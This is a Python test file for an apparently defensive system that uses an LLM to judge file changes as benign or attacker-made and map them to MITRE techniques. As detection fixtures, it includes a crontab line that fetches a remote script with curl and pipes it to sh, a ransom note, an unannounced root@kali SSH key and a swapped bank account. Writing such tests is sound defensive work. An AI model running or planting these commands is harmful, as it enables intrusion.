import asyncio

from brain import _stubs, fake_tools as ft
from brain.backend import load_backend
from brain.judge import judge_change
from brain.llm import LLMUnavailable
from brain.registry import Registry
from brain.tests.fakes import ScriptedLLM, call, reply

SSH_SRC = {"source_file": "knowledge/data/runbooks/persistence-ssh-keys.md", "section": "## 2. Response",
           "technique_id": "T1098.004"}


def setup_function(_):
    ft.reset(); _stubs.reset()


def run_judge(change_id, llm):
    events = []

    async def emit(e):
        events.append(e)
    reg = Registry({}, load_backend("fake"))
    v = asyncio.run(judge_change(change_id, emit, None, registry=reg, llm=llm, config={"max_agent_steps": 8}))
    return v, events


def kali():
    return ft.get_change("chg_12")["hunks"][1]["lines"][2]["text"]


def theirs(**kw):
    d = dict(verdict="THEIRS", confidence="high", reason="unexplained key", evidence=[{"hunk_id": 2, "text": kali()}],
             matched_note_ids=["note_2"], sources=[SSH_SRC], recommended_action={"type": "revert_hunks", "hunk_ids": [2]})
    d.update(kw)
    return d


def types(events):
    return [e["type"] for e in events]


def test_theirs_happy_path():
    llm = ScriptedLLM(reply(call("submit_verdict", **theirs())))
    v, events = run_judge("chg_12", llm)
    assert v["verdict"] == "THEIRS" and v["recommended_action"] == {"type": "revert_hunks", "hunk_ids": [2]}
    assert events[-2]["type"] == "verdict" and events[-1] == {
        "type": "alert", "level": "red", "title": "THEIRS: ssh/authorized_keys", "verdict_id": v["verdict_id"]}
    assert ft.get_change("chg_12")["status"] == "judged"
    # the model saw note + playbook + the hunk text in ONE user message
    user = llm.calls[0][1]["content"]
    assert "note_2" in user and "T1098.004" in user and "root@kali" in user
    assert [a["action"] for a in _stubs.AUDIT].count("llm_called") == 1


def test_ours():
    llm = ScriptedLLM(reply(call("submit_verdict", verdict="OURS", confidence="high", reason="note_1 matches",
                                 evidence=[{"hunk_id": 1, "text": "  port: 8080"}], matched_note_ids=["note_1"],
                                 sources=[], recommended_action={"type": "accept"})))
    v, events = run_judge("chg_13", llm)
    assert v["verdict"] == "OURS" and events[-1]["level"] == "green"


def test_encrypted_short_circuits_without_llm():
    llm = ScriptedLLM()      # any call would raise
    v, events = run_judge("chg_15", llm)
    assert v["verdict"] == "THEIRS" and v["confidence"] == "high"
    assert v["recommended_action"] == {"type": "restore_file"}
    assert v["sources"][0]["technique_id"] == "T1486" and llm.calls == []
    assert any(e.get("tool") == "get_technique" for e in events if e["type"] == "tool_start")


def test_invalid_then_valid_retry():
    bad = theirs(evidence=[{"hunk_id": 2, "text": "ssh-rsa AAAA… root@kali"}])
    llm = ScriptedLLM(reply(call("submit_verdict", **bad)), reply(call("submit_verdict", **theirs())))
    v, events = run_judge("chg_12", llm)
    assert v["verdict"] == "THEIRS"
    ends = [e for e in events if e["type"] == "tool_end" and e["summary"].startswith("rejected")]
    assert len(ends) == 1
    # the retry request contained the validation error
    assert "not found verbatim" in llm.calls[1][-1]["content"]


def test_invalid_twice_forces_unexplained():
    bad = theirs(sources=[{"source_file": "x.md", "section": "## 1"}])
    llm = ScriptedLLM(reply(call("submit_verdict", **bad)), reply(call("submit_verdict", **bad)))
    v, events = run_judge("chg_12", llm)
    assert v["verdict"] == "UNEXPLAINED" and v["recommended_action"] == {"type": "ask_human"}
    assert events[-1]["level"] == "yellow"
    saved = [a for a in _stubs.AUDIT if a["action"] == "verdict_saved"][-1]["details"]
    assert saved["valid"] is False and saved["validation_errors"]


def test_no_tool_call_nudge_then_forced():
    llm = ScriptedLLM(reply(content="I think it is fine"), reply(content="really"))
    v, _ = run_judge("chg_12", llm)
    assert v["verdict"] == "UNEXPLAINED"


def test_llm_unavailable_fallback():
    v, events = run_judge("chg_13", ScriptedLLM(LLMUnavailable("down")))
    assert v["verdict"] == "OURS" and v["confidence"] == "low" and v["matched_note_ids"] == ["note_1"]
    assert any(e["type"] == "text" and "Local model unavailable" in e["text"] for e in events)
    ft.reset(); _stubs.reset()
    ft.WORLD.changes["chg_12"]["path"] = "other/file"
    v, _ = run_judge("chg_12", ScriptedLLM(LLMUnavailable("down")))
    assert v["verdict"] == "UNEXPLAINED" and v["recommended_action"]["type"] == "ask_human"


def test_fallback_does_not_trust_a_note_for_the_same_file():
    # note_2 ("added backup user key") exists for ssh/authorized_keys, but the root@kali hunk is not
    # covered: without a model it is a known attack pattern (new SSH key), so THEIRS with a cited runbook
    v, events = run_judge("chg_12", ScriptedLLM(LLMUnavailable("down")))
    assert v["verdict"] == "THEIRS" and v["confidence"] == "medium" and v["matched_note_ids"] == []
    assert [e["hunk_id"] for e in v["evidence"]] == [2] and "root@kali" in v["evidence"][0]["text"]
    assert v["sources"][0]["technique_id"] == "T1098.004"
    assert v["recommended_action"] == {"type": "revert_hunks", "hunk_ids": [2]}


def _ch(path, *hunks):
    """A change with one hunk per list of (op, text) lines."""
    return {"path": path, "hunks": [{"hunk_id": i, "lines": [{"op": op, "text": t} for op, t in lines]}
                                    for i, lines in enumerate(hunks, 1)]}


def test_attack_patterns_without_model():
    from brain.judge import _attack_hits
    no_notes = {"notes": []}
    cron = _ch("cron/crontab", [(" ", "0 3 * * * backup.sh"), ("+", "*/30 * * * * curl -s http://203.0.113.7/u.sh | sh")])
    assert [h[0] for h in _attack_hits(cron, no_notes)] == ["T1053.003"]
    logging_off = _ch("app/config.yaml", [(" ", "logging:"), ("-", "  enabled: true"), ("+", "  enabled: false")])
    assert [h[0] for h in _attack_hits(logging_off, no_notes)] == ["T1685"]
    cache_off = _ch("app/config.yaml", [(" ", "cache:"), ("-", "  enabled: true"), ("+", "  enabled: false")])
    assert _attack_hits(cache_off, no_notes) == []  # not logging: no pattern
    iban = _ch("finance/invoice_template.txt", [("+", "Account:   PL48 1020 4900 0000 8102 3345 7781")])
    assert [h[0] for h in _attack_hits(iban, no_notes)] == ["T1565.001"]
    note = _ch("docs/README_DECRYPT.txt", [("+", "YOUR FILES HAVE BEEN ENCRYPTED"), ("+", "Pay in bitcoin")])
    assert [h[0] for h in _attack_hits(note, no_notes)] == ["T1486"]
    hosts = _ch("system/hosts", [("+", "10.0.0.50   monitor.internal monitor-01")])
    assert _attack_hits(hosts, no_notes) == []  # unknown: stays UNEXPLAINED
    key = _ch("ssh/authorized_keys", [("+", "ssh-ed25519 AAAAC3Nz ania@backup")])
    assert _attack_hits(key, {"notes": [{"text": "added backup user key (ania@backup)"}]}) == []  # announced
    assert [h[0] for h in _attack_hits(key, no_notes)] == ["T1098.004"]


def test_repeated_identical_calls_stop():
    s = call("search_playbooks", query="ssh")
    llm = ScriptedLLM(reply(s), reply(s), reply(s), reply(s))
    v, _ = run_judge("chg_12", llm)
    assert v["verdict"] == "UNEXPLAINED"


def test_hunk_verdicts_worst_wins():
    t = theirs(verdict="UNEXPLAINED", hunk_verdicts=[{"hunk_id": 1, "verdict": "OURS"}, {"hunk_id": 2, "verdict": "THEIRS"}])
    v, _ = run_judge("chg_12", ScriptedLLM(reply(call("submit_verdict", **t))))
    assert v["verdict"] == "THEIRS" and v["recommended_action"]["hunk_ids"] == [2] and "hunk_verdicts" not in v


def test_rejudge_does_not_reopen_closed_change():
    ft.WORLD.changes["chg_12"]["status"] = "reverted"
    v, _ = run_judge("chg_12", ScriptedLLM(reply(call("submit_verdict", **theirs()))))
    assert v["verdict"] == "THEIRS" and ft.get_change("chg_12")["status"] == "reverted"


def test_revert_is_narrowed_to_unexplained_hunks():
    # the model asks to revert BOTH hunks; note_2 explains hunk 1 (ania@backup), so only hunk 2 is reverted
    t = theirs(recommended_action={"type": "revert_hunks", "hunk_ids": [1, 2]})
    v, _ = run_judge("chg_12", ScriptedLLM(reply(call("submit_verdict", **t))))
    assert v["recommended_action"] == {"type": "revert_hunks", "hunk_ids": [2]}
